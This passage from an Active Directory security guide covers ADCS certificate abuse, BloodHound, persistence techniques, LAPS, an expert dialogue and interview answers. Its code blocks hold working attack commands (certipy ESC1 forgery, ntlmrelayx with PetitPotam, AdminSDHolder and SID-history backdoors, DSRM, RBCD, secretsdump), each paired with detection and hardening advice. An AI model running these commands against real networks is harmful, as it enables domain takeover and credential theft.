The core insight: if an attacker can get a certificate that authenticates them as a Domain Admin, they can get a TGT as Domain Admin via PKINIT (Public Key cryptography for Kerberos). And certificate misconfigurations often allow any domain user to get just such a certificate. Unlike a password, a certificate can be valid for years. And unlike a Golden Ticket, a certificate-based authentication generates "normal" Kerberos events.

ADCS attacks have rapidly become one of the most impactful attack classes in Active Directory environments, largely because:
1. ADCS is deployed in most enterprise environments
2. The misconfigurations are extremely common and easy to create accidentally
3. The impact is complete domain compromise
4. Detection is hard because the authentication looks legitimate

#### Technical Depth

```
ADCS ARCHITECTURE:

Certificate Authority (CA)
├── Stores: CA certificate and private key (EXTREMELY sensitive!)
├── Issues: certificates based on templates
└── Web Enrollment: HTTP interface for requesting certificates (often NTLM-authed)

Certificate Templates
├── Define: what the certificate can be used for (EKU)
├── Define: who can enroll (enrollment permissions)
├── Define: what goes in the Subject (name)
└── ATTACK SURFACE: misconfigurations here = domain compromise

PKINIT (Public Key Kerberos):
  User presents certificate during AS-REQ
  KDC verifies certificate is from trusted CA
  KDC issues TGT as the user in the certificate
  THIS IS THE FINAL STEP IN EVERY ADCS ATTACK
```

**ESC1 — The Most Common and Impactful Misconfiguration:**

```bash
# ESC1 CONDITIONS (all must be true):
# 1. Certificate template has "Enrollee Supplies Subject" (ENROLLEE_SUPPLIES_SUBJECT) flag
#    This means the requester can specify WHO the certificate is for (not just themselves!)
# 2. Certificate template has Client Authentication EKU
#    (meaning the cert can be used to authenticate to AD)
# 3. Some group (including Domain Users) has Enroll permission on the template

# FINDING ESC1:
# Certipy (Python — cross-platform, works from Linux):
pip3 install certipy-ad

certipy find \
  -u user@corp.local \
  -p Password123 \
  -dc-ip 192.168.1.10 \
  -vulnerable \
  -stdout

# Output highlights:
# [!] Vulnerabilities
#   ESC1 : 'CORP.LOCAL\\Domain Users' can enroll, enrollee supplies subject
#           and template allows client authentication

# EXPLOITING ESC1 (request cert as Domain Admin):
certipy req \
  -u regularuser@corp.local \
  -p Password123 \
  -ca 'CORP-CA' \
  -template 'VulnerableTemplate' \
  -upn administrator@corp.local \
  -dc-ip 192.168.1.10

# Output: administrator.pfx (certificate + private key)

# AUTHENTICATING WITH THE CERTIFICATE:
certipy auth \
  -pfx administrator.pfx \
  -domain corp.local \
  -dc-ip 192.168.1.10

# Output:
# [*] Got hash for 'administrator@corp.local': aad3b435b51404ee:ADMINISTRATOR_NT_HASH
# NT Hash can be used directly for PtH, or you have a TGT

# Alternatively with Rubeus (Windows):
Rubeus.exe asktgt /user:administrator /certificate:admin.pfx /password:certipy /ptt
```

**Other ESC Vulnerabilities:**

```bash
# ESC2: Template has Any Purpose EKU or no EKU
# → Certificate can be used for client authentication even if not explicitly stated
certipy req -u user@corp.local -p Pass -ca 'CORP-CA' -template 'VulnerableESC2' \
  -upn administrator@corp.local

# ESC4: Template has write permissions for non-admin principal
# → Modify template to add ESC1 conditions
certipy template \
  -u user@corp.local \
  -p Pass \
  -dc-ip DC_IP \
  -template VulnerableTemplate \
  -save-old  # Save original template (for cleanup)
# Then exploit as ESC1

# ESC6: CA has EDITF_ATTRIBUTESUBJECTALTNAME2 flag
# → ANY template on this CA allows specifying arbitrary SAN (like ESC1 for everything)
# Check: certipy find output shows ESC6

# ESC8: NTLM relay to AD CS web enrollment (/certsrv/certfnsh.asp)
# → Relay authentication from DC$ to CA web enrollment
# → Get certificate for the DC computer account
# → Use machine certificate for authentication → S4U2Self → Domain Admin token
python3 ntlmrelayx.py \
  -t http://CA_IP/certsrv/certfnsh.asp \
  --adcs \
  --template "DomainController"

# Then trigger DC authentication (printerbug, PetitPotam, etc.):
python3 PetitPotam.py -u user -p pass -d corp.local ATTACKER_IP DC_IP

# ══════════════════════════════════════════════════════════════
# ADCS DEFENSE
# ══════════════════════════════════════════════════════════════

# 1. Run Certipy/Certify in "find" mode — audit your own templates:
certipy find -u user@corp.local -p pass -dc-ip DC_IP -vulnerable

# 2. Fix ESC1: Remove "Enrollee Supplies Subject" from templates
#    In Certificate Templates Console:
#    Template → Properties → Subject Name → untick "Supply in request"
#    Or use "Build from Active Directory information" (enforces who you are)

# 3. Disable web enrollment if not needed (eliminates ESC8)
# 4. Enable EPA (Extended Protection for Authentication) on web enrollment
# 5. Require CA manager approval for sensitive templates
# 6. Monitor Event ID 4886: Certificate Services received a certificate request
#    Alert: certificate requested for UPN of privileged user by non-privileged account
```

---

### BloodHound — Attack Path Analysis

#### Plain English

BloodHound is the single most impactful offensive tool ever created for Active Directory. Before BloodHound (released 2016), finding a path from a regular domain user to Domain Admin required hours or days of manual enumeration and creative thinking. After BloodHound, it takes minutes.

BloodHound treats Active Directory as a graph. Users, computers, groups, GPOs, OUs — these are all nodes in the graph. "Is a member of", "Has admin rights on", "Can control", "Has session on" — these are edges. BloodHound collects all this data from AD and visualizes it as a graph, then lets you run queries to find paths.

The key insight: **most organizations have an unbroken chain of relationships from any regular user to Domain Admin**. It might go: regular user → has local admin on WORKSTATION01 (because someone accidentally gave them local admin) → WORKSTATION01 has a session of HELPDESK01 user → HELPDESK01 is a member of IT-Support group → IT-Support group has GenericAll on SYSADMIN user → SYSADMIN is a Domain Admin. Four hops. BloodHound finds it in seconds.

#### Technical Depth

```
BLOODHOUND DATA COLLECTION:

SharpHound (C# — Windows): preferred for stealth, runs in memory
  SharpHound.exe -c All -d corp.local --zipfilename bh_data.zip
  SharpHound.exe -c ACL,Session,LocalAdmin,Group,ObjectProps,Container,GPOLocalGroup

bloodhound-python (Python — cross-platform, works from Linux):
  pip3 install bloodhound
  bloodhound-python -u user -p pass -d corp.local -dc DC_IP \
    -c All --zip

DATA COLLECTED:
  ├── Group memberships (who is member of what)
  ├── ACEs (Access Control Entries) — who can do what to AD objects
  ├── Sessions (who is logged into which machine — requires local admin!)
  ├── Local admin rights (who has local admin on which machine)
  ├── GPO delegations (who controls which GPOs applied to where)
  └── Domain trusts and SID history

BLOODHOUND ANALYSIS:

Neo4j database stores graph data.
BloodHound GUI provides:
  - Visual path finding
  - Pre-built queries
  - Custom Cypher queries

PRE-BUILT QUERIES (most useful for attackers):
  "Find Shortest Paths to Domain Admins"
  "Find Principals with DCSync Rights"
  "Shortest Path from Kerberoastable Users"
  "Find ASREPRoastable Users"
  "Find All Paths from Domain Users to High Value Targets"
  "Computers Where Domain Users are Local Admin"
  "Find Computers with Unsupported Operating Systems"

CYPHER QUERIES (Neo4j):

// Find all paths from user to Domain Admins:
MATCH p=shortestPath((u:User {name:"JSMITH@CORP.LOCAL"})-[*1..]->(g:Group {name:"DOMAIN ADMINS@CORP.LOCAL"}))
RETURN p

// Find users with paths to DA through fewer than 5 hops:
MATCH p=shortestPath((u:User)-[*1..4]->(g:Group {name:"DOMAIN ADMINS@CORP.LOCAL"}))
WHERE u.name <> g.name RETURN p LIMIT 25

// Find computers where domain users have local admin:
MATCH (u:Group {name:"DOMAIN USERS@CORP.LOCAL"})-[:AdminTo]->(c:Computer) RETURN c.name

// Find accounts with DCSync rights:
MATCH (n)-[:DCSync]->(d:Domain) RETURN n.name

// Find Kerberoastable accounts with a path to DA:
MATCH p=shortestPath((u:User {hasspn:true})-[*1..]->(g:Group {name:"DOMAIN ADMINS@CORP.LOCAL"}))
RETURN p

BLOODHOUND ENTERPRISE (commercial):
  - Continuous attack path monitoring
  - Quantifies risk (how many paths exist to DA?)
  - Tracks path reduction over time
  - Attack path choke points identification
```

---

### Domain Persistence Techniques

```bash
# ══════════════════════════════════════════════════════════════
# 1. AdminSDHolder Abuse
# ══════════════════════════════════════════════════════════════

# AdminSDHolder: special container in AD
# SDProp (Security Descriptor Propagator) runs every 60 minutes
# Copies AdminSDHolder's ACL to all "protected" accounts (DA, EA, Schema Admins, etc.)
#
# ATTACK: Add malicious ACE to AdminSDHolder → propagates to ALL protected accounts
# This creates persistence that survives explicit ACL changes to individual accounts!

# Add genericAll ACE for attacker's account to AdminSDHolder:
Import-Module .\PowerView.ps1
Add-ObjectAcl -TargetDN "CN=AdminSDHolder,CN=System,DC=corp,DC=local" \
  -PrincipalIdentity "hacker-user" \
  -Rights All \
  -Verbose

# Wait ~60 minutes OR trigger SDProp manually (requires DA):
Invoke-ADSDPropagation  # PowerView function, forces immediate propagation

# Now hacker-user has GenericAll on ALL protected accounts
# → Reset Domain Admin password → become DA
Set-DomainUserPassword -Identity Administrator \
  -AccountPassword (ConvertTo-SecureString "NewPass123!" -AsPlainText -Force)

# Detection: Monitor AdminSDHolder ACL changes (Event ID 5136 — AD object modified)
# Prevention: Alert on changes to CN=AdminSDHolder,CN=System,DC=... in SIEM

# ══════════════════════════════════════════════════════════════
# 2. Golden SAML — Cloud Persistence
# ══════════════════════════════════════════════════════════════

# SAML (Security Assertion Markup Language): used for SSO to cloud apps
# AD FS (Active Directory Federation Services): SAML token issuer
# If ADFS signing certificate or private key is compromised:
#   → Forge SAML assertions for any user → access cloud apps as anyone

# Obtain ADFS token signing certificate:
# (from ADFS server, requires admin access)
# Exported as PFX, then used with tools like ADFSpoof or SilverSaml

# Impact: Access to Microsoft 365, AWS SAML federation, Salesforce, Okta, etc.
# Even if the ADFS server is rebuilt, forged tokens still work until certificate changes
# RECOVERY: rotate ALL ADFS signing certificates

# ══════════════════════════════════════════════════════════════
# 3. DSRM Password Abuse
# ══════════════════════════════════════════════════════════════

# DSRM = Directory Services Restore Mode
# Every DC has a local DSRM Administrator account
# By default, DSRM account can only be used in offline "repair" mode

# ATTACK: Set DSRM password (requires DA on DC) via NTDSUtil:
# ntdsutil
# set dsrm password
# reset password on server dc01.corp.local
# q; q
# New password: [set something attacker knows]

# Enable network login with DSRM account (registry key on DC):
Set-ItemProperty -Path "HKLM:\System\CurrentControlSet\Control\Lsa" `
  -Name "DsrmAdminLogonBehavior" -Value 2

# Now can PtH with DSRM hash from any network location to access the DC:
python3 psexec.py -hashes :DSRM_HASH Administrator@DC_IP

# Detection: Monitor registry key DsrmAdminLogonBehavior changes on DCs

# ══════════════════════════════════════════════════════════════
# 4. SID History Injection
# ══════════════════════════════════════════════════════════════

# SID History: attribute that stores a user's historical SIDs from previous domains
# Used legitimately when migrating users between domains
# ATTACK: inject SID of privileged account into a normal user's SID history
# → When that user authenticates, their SID history SIDs are included in their token
# → If SID history contains Domain Admin SID → user has DA access without being a DA

# Requires: Domain Admin to modify SID history
# Persistence: survives password changes, group membership changes, etc.

# With Mimikatz (requires patching ntdll.dll or SYSTEM on DC):
privilege::debug
sid::patch  # patch ntdll to allow SID history modification
sid::add /sam:regularuser /new:S-1-5-21-[DOMAIN_SID]-512  # 512 = Domain Admins RID

# Detection:
# Event ID 4765: SID History was added to an account (if auditing enabled)
# Monitor ms-DS-SID-History attribute changes in SIEM

# ══════════════════════════════════════════════════════════════
# 5. Machine Account Quota — Computer Account Creation
# ══════════════════════════════════════════════════════════════

# By default, every domain user can create up to 10 computer accounts
# Computer accounts can be used for:
# - Kerberos attacks (S4U2Self)
# - Constrained delegation abuse
# - RBCD (Resource-Based Constrained Delegation) attacks

# Create computer account (no special permissions needed!):
python3 addcomputer.py corp.local/regularuser:Password123 \
  -dc-ip DC_IP \
  -computer-name EVILPC$ \
  -computer-pass EvilPassword123

# RBCD attack with this computer account:
# (requires GenericAll/GenericWrite on target computer)
python3 rbcd.py corp.local/regularuser:Password123 \
  -delegate-from EVILPC$ \
  -delegate-to TARGETPC$ \
  -dc-ip DC_IP \
  -action write

# Get Service ticket as DA for target:
python3 getST.py corp.local/EVILPC$:EvilPassword123 \
  -spn cifs/TARGETPC.corp.local \
  -impersonate Administrator \
  -dc-ip DC_IP

# Defense: Set ms-DS-MachineAccountQuota to 0
Set-ADDomain -Identity corp.local -Replace @{"ms-DS-MachineAccountQuota"="0"}
```

---

### LAPS (Local Administrator Password Solution)

#### Plain English

LAPS solves a classic problem: every Windows computer in a domain used to have the same local Administrator password. If an attacker compromised one machine and got the local admin password, they had local admin on every other machine in the domain (or at least every machine in that OU). LAPS fixes this by assigning a unique, random password to the local Administrator account on each machine. The password is stored in Active Directory, rotated automatically (typically every 30 days), and only specific accounts are allowed to read it.

The catch? The LAPS password is stored as a plaintext attribute (`ms-Mcs-AdmPwd`) in AD, protected only by AD permissions. If too many accounts have read access to that attribute — which is common, because "helpdesk needs to reset local admin passwords" — then reading LAPS passwords becomes a path to lateral movement.

#### Technical Depth

```bash
# ══════════════════════════════════════════════════════════════
# FINDING AND READING LAPS PASSWORDS
# ══════════════════════════════════════════════════════════════

# PowerShell — read LAPS password for specific computer:
Get-ADComputer WORKSTATION01 -Properties ms-Mcs-AdmPwd | Select ms-Mcs-AdmPwd

# Find ALL computers where current user can read LAPS password:
Get-ADComputer -Filter * -Properties ms-Mcs-AdmPwd |
  Where-Object {$_."ms-Mcs-AdmPwd" -ne $null} |
  Select-Object Name, ms-Mcs-AdmPwd

# pyLAPS (Python — cross-platform):
pip3 install pyLAPS
pyLAPS --action read -u user -p pass -d corp.local --dc-ip DC_IP

# LAPSToolkit (PowerShell — find who can read LAPS):
Find-LAPSDelegatedGroups  # Find groups/users that can read LAPS passwords
Get-LAPSComputers         # Find all computers with LAPS enabled and accessible passwords

# CrackMapExec — read LAPS from accessible computers:
crackmapexec smb 192.168.1.0/24 -u admin -p pass --laps

# ══════════════════════════════════════════════════════════════
# LAPS v2 (Windows LAPS — built into Windows 11/Server 2022)
# ══════════════════════════════════════════════════════════════

# Attribute: msLAPS-Password (encrypted! no longer plaintext)
# Supports: AES-256 encryption of the stored password
# Supports: passphrase mode (more human-readable passwords)
# Better than legacy LAPS: encryption at rest, more granular permissions

# Read Windows LAPS password (requires specific permissions):
Get-LapsADPassword -Identity WORKSTATION01 -AsPlainText

# ══════════════════════════════════════════════════════════════
# LAPS SECURITY HARDENING
# ══════════════════════════════════════════════════════════════

# 1. Audit who has read access to ms-Mcs-AdmPwd:
Get-ADComputer WORKSTATION01 -Properties * |
  ForEach-Object {
    Get-Acl "AD:\$($_.DistinguishedName)" |
    Select-Object -ExpandProperty Access |
    Where-Object {$_.ObjectType -eq 'ms-Mcs-AdmPwd'}
  }

# 2. Use AD tiering — only Tier 1 admins read LAPS for servers, Tier 2 for workstations
# 3. Enable LAPS v2 with encrypted storage (Windows LAPS)
# 4. Deploy LAPS to ALL Windows machines (gaps create target-of-opportunity)
# 5. Monitor LAPS password reads in SIEM:
#    Event ID 4662 on computer object with msLAPS-Password or ms-Mcs-AdmPwd property access
```

---

## Expert Discussion: Active Directory Security

*Alex (Senior Red Team Engineer) and Jordan (AD Security Architect / Detection Engineer) discuss the state of Active Directory security.*

---

**Alex:** Jordan, I want to start with a confession. The question I get most often from clients after an engagement is "how did you get Domain Admin so fast?" And honestly, most of the time it's not because we're doing something clever. It's BloodHound. We collect data, run "Shortest Path to Domain Admins," and follow the graph. I've had engagements where I was Domain Admin in 45 minutes.

**Jordan:** That's not a confession, that's a fact. BloodHound fundamentally changed the economics of AD compromise. Before BloodHound, finding attack paths required expertise and experience — you had to know to look for misconfigured ACEs, nested group memberships, admin session data. BloodHound made that knowledge automatic. What used to take a senior consultant a week now takes any pentester an hour.

**Alex:** The thing that still surprises organizations is the "shortest path" result. They expect it to go: regular user → some big escalation → Domain Admin. Instead it goes: regular user → has local admin on PC1 → PC1 has session from IT-HELPDESK → IT-HELPDESK is in "Desktop Support" group → Desktop Support has GenericWrite on SYSADMIN account → SYSADMIN is in Domain Admins. Five relationships. None of them individually seem terrible.

**Jordan:** And that's the choke point insight — BloodHound isn't just for attackers. The question for defenders is: what's the minimum set of relationships we need to change to break ALL paths to Domain Admin? BloodHound Enterprise quantifies this. Sometimes you break 80% of attack paths by fixing one misconfigured group membership.

**Alex:** Let's talk about Kerberos versus NTLM in modern environments. I still see NTLM everywhere. What's the realistic path to eliminating it?

**Jordan:** The honest answer is that NTLM elimination is a multi-year project for most enterprises. The blockers are: legacy applications that only speak NTLM, network devices that use NTLM for authentication, NAS appliances that don't support Kerberos properly. But you can get most of the benefit by: blocking NTLMv1 entirely (it's cryptographically broken, no reason to have it), requiring NTLMv2 only, and enabling NTLM auditing to find what's actually using it.

**Alex:** I had a client last year who ran NTLM auditing for a month and discovered their ERP system made NTLM auth calls to a server on the other side of the network whenever a user exported a report. That server had a very privileged service account. Pure accident — nobody designed that, it just happened through years of organic growth.

**Jordan:** That's the story of 90% of AD security issues. Not intentional backdoors — organic accumulation of technical debt. Someone needed to do something, found a quick way that worked, and nobody cleaned it up.

**Alex:** ADCS — let's spend time here because it feels like the attack class of the decade right now. ESC1 is so common it's almost boring to find anymore. What's the current state?

**Jordan:** Certipy made ESC1 exploitation trivial. But I want to emphasize: ESC8 (NTLM relay to web enrollment) is often overlooked because it requires an additional step (triggering DC authentication), but it's devastatingly effective. In an environment where web enrollment is running and EPA is disabled — which is almost every ADCS deployment — ESC8 gives you a domain controller certificate, which gives you domain admin, in minutes.

**Alex:** And the detection gap for ADCS attacks is significant. When I exploit ESC1, the logs show: "user A requested a certificate for template X." Looks totally normal to a defender who doesn't know template X is misconfigured. There's no "ATTACK IN PROGRESS" log.

**Jordan:** Microsoft introduced ADCS-specific detections in Defender for Identity relatively recently. But custom SIEM rules are possible: alert when a certificate is requested where the Subject Alternative Name or Subject CN doesn't match the requesting user's UPN. That pattern is ESC1/ESC6 exploitation.

**Alex:** Let me raise something that I think the community underappreciates: domain admin is no longer the endpoint. Forest admin is. I see organizations that treat "Domain Admin" as the crown jewel but have five domains in a forest with weak inter-domain controls. Getting DA in the dev domain → compromise the forest → compromise every domain including production.

**Jordan:** This is the "security boundary is the forest" principle and organizations consistently get it wrong. The attack chain: domain B has weaker security → attacker gets DA in domain B → forge inter-realm ticket with domain B's trust key → domain A's DCs accept it → domain A compromised → forest wide game over.

**Alex:** The Enterprise Admin group is often forgotten too. Most security policies protect Domain Admins, but Enterprise Admins can modify schema, add domains to the forest, and have admin rights in every domain. Protecting DA but not EA is half-protection.

**Jordan:** And Schema Admins — theoretically they just modify the schema, but schema modifications can introduce new attributes that affect how authentication works. A clever attacker with Schema Admin access can make very subtle, persistent changes.

**Alex:** Pass-the-Hash versus Pass-the-Ticket — when do you use which in an engagement?

**Jordan:** PtH when you have NTLM hashes and the target services accept NTLM. PtT (specifically with TGTs) when you want Kerberos authentication — which is preferred by modern services and more likely to succeed in environments that block NTLM. Golden Ticket is PtT elevated to "you can go anywhere." I use Golden Tickets sparingly because they're more detectable now that Defender for Identity is common.

**Alex:** Credential Guard has made LSASS dumping much harder in modern Windows environments. What's the adaptation?

**Jordan:** Several. First, not every system has Credential Guard even in modern environments — compatibility issues, legacy drivers, Hyper-V not enabled. Second, Credential Guard only protects interactive logon credentials — remote service tokens, certain RDP scenarios, still extractable. Third, DCSync doesn't need LSASS — you go over the network to the DC instead. Fourth, ADCS — certificate theft doesn't require LSASS at all.

**Alex:** Speaking of alternatives to LSASS, the rise of "living off the land" techniques for credential access: Task Manager process dump, procdump, comsvcs.dll MiniDump, Windows Error Reporting. All of these produce an LSASS dump without using Mimikatz directly.

**Jordan:** Defenders who only look for "Mimikatz" in process names or signatures miss all of this. Behavioral detection — specifically, any process opening LSASS with `PROCESS_VM_READ` access — catches these. Sysmon Event ID 10 (process access) on lsass.exe is the detection. Microsoft Defender uses this. But it generates a lot of noise from legitimate security tools that also read LSASS.

**Alex:** Let me ask about the Protected Users security group — underused?

**Jordan:** Massively underused. If you put a user in Protected Users: no NTLM authentication, no DES or RC4 for Kerberos (AES only), credential not cached on machines they log into, TGT lifetime 4 hours not 10. For privileged accounts — Domain Admins, Enterprise Admins — there's almost no reason NOT to add them to Protected Users. The main concern is legacy applications that need NTLM or RC4, which privileged accounts shouldn't be using anyway.

**Alex:** Authentication silos combined with Protected Users is a really powerful combination. Essentially: privileged accounts can only authenticate from specific machines, and those machines can only be accessed by privileged accounts. It doesn't eliminate attacks but it dramatically limits lateral movement opportunity.

**Jordan:** Tiered administration model does the same thing conceptually: Tier 0 (domain controllers, ADCS), Tier 1 (servers), Tier 2 (workstations). Admins use a different credential for each tier. Tier 2 admin credentials aren't used for Tier 0 systems, so compromising a helpdesk workstation doesn't give you credentials that work on DCs.

**Alex:** The irony of AD security in 2024: we have all these incredible defensive tools — Defender for Identity, Protected Users, Tiered Administration, Credential Guard, LAPS v2. And most organizations haven't deployed more than two of them. The gap between what's possible and what's implemented is enormous.

**Jordan:** Change management, compatibility concerns, budget, resource constraints. Security is always in competition with operational continuity. "We can't add those servers to Protected Users because the payroll application breaks." And the payroll application breaks because it's using RC4 Kerberos which is 30 years old. Fixing the root cause takes a project, a budget, vendor involvement. Security controls get the blame.

**Alex:** Final thought: what's the one AD security control that organizations should implement TODAY if they haven't?

**Jordan:** Microsoft Defender for Identity (MDI). It's relatively inexpensive, it deploys as a sensor on domain controllers (no agents on endpoints), it specifically detects Golden Tickets, DCSync, Kerberoasting, pass-the-hash, and ADCS attacks. It's the security control that specifically attacks the attacker toolchain that every red teamer uses. If you have AD and you're not running MDI, you're missing detections that would catch the majority of what we've discussed today.

**Alex:** Mine is BloodHound Community Edition — but as a defender. Run it against your own environment. See what attackers see. Fix the shortest paths to Domain Admin. Then run it again. It's free, it's powerful, and the output tells you exactly what to fix. If you fix the top 10 paths BloodHound shows you to Domain Admin, you've made your organization dramatically harder to compromise.

---

## Top 10 Interview Questions: Active Directory Security

---

### Q1: Explain Kerberoasting. How does it work, why is it effective, and how do you defend against it?

**Answer:**

**How it works:**
Kerberoasting exploits the Kerberos TGS (Ticket Granting Service) mechanism. In Active Directory, any authenticated domain user can request a service ticket (TGS) for any registered Service Principal Name (SPN). The KDC encrypts the service ticket using the NT hash of the service account that owns that SPN.

An attacker with any domain credentials requests TGS tickets for all registered SPNs. The encrypted tickets are taken offline. Since they're encrypted with the service account's password hash, they can be brute-forced with tools like Hashcat. The KDC doesn't know the attacker is cracking — it just sees a legitimate TGS request. There's no lockout for offline cracking.

**Why it's effective:**
- RC4 (NTLM hash) encryption is the default, and MD4 (NTLM) is fast to crack
- Service accounts often have static, manually-set passwords that don't rotate
- Old service accounts often have passwords from password policies that are years old
- GPUs can attempt billions of NTLM hashes per second
- Any domain user can do this — no special permissions needed

**Impact:** Cracked service account passwords often have high privileges (SQL Server admin, domain admin) because service accounts are commonly over-privileged.

**Defense:**
1. **Use gMSA (Group Managed Service Accounts)** — Windows auto-rotates 120-character random password every 30 days. Practically impossible to crack.
2. **Enforce long random passwords** for existing service accounts (30+ characters)
3. **AES-only enforcement** for service accounts (set `msDS-SupportedEncryptionTypes` to AES128/AES256 only) — makes cracking slower but not impossible
4. **Monitor Event ID 4769** — TGS requests for service accounts with RC4 encryption type (0x17), especially in bulk
5. **Privilege audit** — service accounts should have minimal required permissions; if cracked, the impact should be limited

---

### Q2: What is the difference between a Golden Ticket and a Silver Ticket attack?

**Answer:**

**Golden Ticket:**
- **What's forged:** The TGT (Ticket Granting Ticket) — the master credential
- **Key required:** The `krbtgt` NT hash (the KDC's master key for the domain)
- **Valid for:** ANY service in the domain — the forged TGT can be exchanged for any service ticket
- **DC interaction:** The forged TGT is presented to the DC which then issues real service tickets
- **Scope:** Entire domain (or forest with extra steps)
- **Validity period:** Can be set to anything — commonly forged for 10 years for persistence
- **Detectability:** Medium — DC processes the TGT and some logs are generated; Defender for Identity specifically detects anomalous PAC content and encryption types

**Silver Ticket:**
- **What's forged:** A TGS (service ticket) for a specific service
- **Key required:** The service account's NT hash (much easier to obtain than krbtgt)
- **Valid for:** One specific service only (e.g., CIFS on fileserver.corp.com)
- **DC interaction:** NONE — the service validates the ticket using its own hash, no DC contact
- **Scope:** Specific targeted service only
- **Validity period:** Can also be long-lived
- **Detectability:** Lower — no DC logs because DC is never contacted. Only detectable via network analysis or if PAC validation is enabled (expensive)

**When attackers use each:**
- Golden Ticket: after domain compromise, for persistent access to everything
- Silver Ticket: for targeted, stealthy access to specific services; doesn't require krbtgt (lower-value hash)

**Defense:**
- Golden Ticket: Rotate krbtgt password TWICE (invalidates current + previous); monitor for tickets with long lifetimes
- Silver Ticket: Enable PAC validation (Kerberos KDC PAC validation); strong service account passwords; privileged account management

---

### Q3: What is AS-REP Roasting and how does it differ from Kerberoasting?

**Answer:**

**AS-REP Roasting:**
Targets accounts that have the `DONT_REQ_PREAUTH` flag set in `userAccountControl`. Normally, when a client sends an AS-REQ to the KDC, it includes a pre-authentication timestamp encrypted with the user's NT hash — this proves they know the password. For accounts with `DONT_REQ_PREAUTH`, the KDC skips this check and immediately returns an AS-REP containing data encrypted with the account's NT hash. An attacker can send an AS-REQ without credentials for these accounts and receive encrypted data to crack offline.

**Key Differences:**

| | AS-REP Roasting | Kerberoasting |
|---|---|---|
| Authentication needed | NO (can be done anonymously with username only) | YES (any domain user) |
| What's cracked | AS-REP encrypted data (password hash) | TGS encrypted data (service account hash) |
| Who can be targeted | Users with DONT_REQ_PREAUTH flag | Users/services with registered SPNs |
| Hashcat mode | 18200 | 13100 (RC4), 19700 (AES) |
| How common | Less common (flag is rarely legitimately needed) | More common (service accounts everywhere) |

**Combined attack:** If you can AS-REP roast without credentials, you might crack a domain user's password → use that password for Kerberoasting → crack a service account password → escalate. This allows attacking AD with zero initial domain credentials.

---

### Q4: Explain the BloodHound tool and how defenders can use it.

**Answer:**

BloodHound is a graph-based attack path analysis tool for Active Directory (and now Azure AD). It was created by security researchers and released in 2016, fundamentally changing how both attackers and defenders understand AD security.

**Technical Architecture:**
- **SharpHound / bloodhound-python**: data collectors that enumerate AD (group memberships, ACLs, sessions, local admin rights, GPO info, trust relationships)
- **Neo4j**: graph database where collected data is stored as nodes (users, computers, groups) and edges (relationships like MemberOf, AdminTo, HasSession)
- **BloodHound GUI**: visualizes the graph and runs queries

**How attackers use it:**
Run "Shortest Paths to Domain Admins" → follow the highlighted path → compromise intermediate systems → reach Domain Admin

**How defenders use it (and SHOULD use it):**

1. **Attack surface quantification**: "How many paths to Domain Admin exist from Domain Users?" Answer: 847. Fix controls to reduce to zero.

2. **Choke point identification**: Which single node, if removed, would break the most attack paths? Fix that first.

3. **Specific finding remediation**:
   - "Computers where Domain Users are Local Admin" → investigate and remove unnecessary local admin rights
   - "Principals with DCSync Rights" → audit and remove unnecessary replication permissions
   - "Kerberoastable accounts with paths to DA" → fix service account passwords and privilege levels

4. **Ongoing monitoring**: BloodHound Enterprise provides continuous monitoring — any new path to Domain Admin generates an alert

5. **Third-party variant detection**: PurpleKnight and similar tools use similar methodology to audit specific security control implementations

**Key point:** Organizations that run BloodHound against themselves and systematically fix the paths it reveals are dramatically harder to compromise. The tool that makes attacks easy also makes defense measurable.

---

### Q5: What are ADCS ESC1 and ESC8 attacks? How do they lead to domain compromise?

**Answer:**

**ESC1 (Enrollee Supplies Subject):**

Preconditions:
1. A certificate template has the "Supply in the request" option enabled (ENROLLEE_SUPPLIES_SUBJECT flag)
2. The template includes Client Authentication in its EKU (Extended Key Usage)
3. Domain Users (or a broad group) has Enroll permission on the template

Exploitation:
Any domain user requests a certificate from this template, but specifies `administrator@corp.local` as the Subject Alternative Name UPN. Since the template allows the requester to specify the subject, the CA happily issues a certificate that authenticates as the domain administrator. The attacker then uses PKINIT (Public Key Kerberos) to authenticate with this certificate and receives a TGT as Domain Admin.

```
regularuser → requests cert claiming to be Administrator → CA issues cert
→ PKINIT → TGT as Administrator → Domain Admin
```

**ESC8 (NTLM Relay to Web Enrollment):**

AD CS includes a web enrollment interface at `/certsrv/`. By default, this interface authenticates users via NTLM. Attackers use NTLM relay:

1. Trigger DC authentication to attacker's machine (PetitPotam, PrinterBug exploits)
2. Relay DC's NTLM authentication to the CA's web enrollment interface
3. Request a certificate as the Domain Controller machine account (`DC01$`)
4. The DC certificate can be used to authenticate the DC
5. Use S4U2Self (Kerberos extension) to get a service ticket for any user (including Domain Admin) as the DC
6. Access DC as Domain Admin

**ESC8 requires:** Web enrollment running, EPA (Extended Protection for Authentication) not enabled (default is disabled)

**Why these matter:** ADCS attacks bypass many traditional AD security controls. The authentication ultimately uses certificates which generate different (and less monitored) log events. Certificate-based persistence survives password resets.

**Defense:** Run `certipy find -vulnerable` to discover vulnerable templates; remove ENROLLEE_SUPPLIES_SUBJECT from sensitive templates; enable EPA on web enrollment; disable web enrollment if not needed.

---

### Q6: What is DCSync and how do you detect and prevent it?

**Answer:**

**What it is:**
DCSync is an attack that uses the MS-DRSR (Directory Replication Service Remote Protocol) to request password hash replication from a Domain Controller, simulating a DC-to-DC replication request. Domain Controllers routinely replicate directory data between themselves to maintain consistency. The replication protocol requires specific permissions on the domain object.

**Permissions required:**
- `DS-Replication-Get-Changes` (GUID: 1131f6aa-9c07-11d1-f79f-00c04fc2dcd2)
- `DS-Replication-Get-Changes-All` (GUID: 1131f6ad-9c07-11d1-f79f-00c04fc2dcd2)

These permissions are held by Domain Admins, Enterprise Admins, and Domain Controllers by default. Any account that has been delegated these rights (misconfiguration) can also perform DCSync.

**Impact:**
```bash
python3 secretsdump.py corp.local/DomainAdmin:pass@DC_IP -just-dc
```
Dumps NT hashes for ALL domain users in seconds. This includes the `krbtgt` hash (enabling Golden Tickets), every privileged account's hash, and every regular user's hash for password cracking.

**Detection:**
- **Event ID 4662** on the domain object: filter for `Object Type: {19195a5b-...}` (domainDNS) and `Access Mask: 0x100`; alert when the account triggering this is NOT a Domain Controller
- **Microsoft Defender for Identity**: has specific detection for DCSync, alerts within minutes
- **Network-based**: DCSync traffic is RPC to port 135 and dynamic ports from a non-DC source to a DC; network monitoring can flag this

**Prevention:**
- Regular audit of who has DS-Replication rights: `Get-ObjectAcl -DistinguishedName "DC=corp,DC=local" -ResolveGUIDs | Where-Object {$_.ObjectType -match "DS-Replication"}`
- Remove any non-DC, non-DA accounts from replication permissions
- Deploy Microsoft Defender for Identity on all Domain Controllers
- Tiered administration: protect accounts that have DCSync rights

---

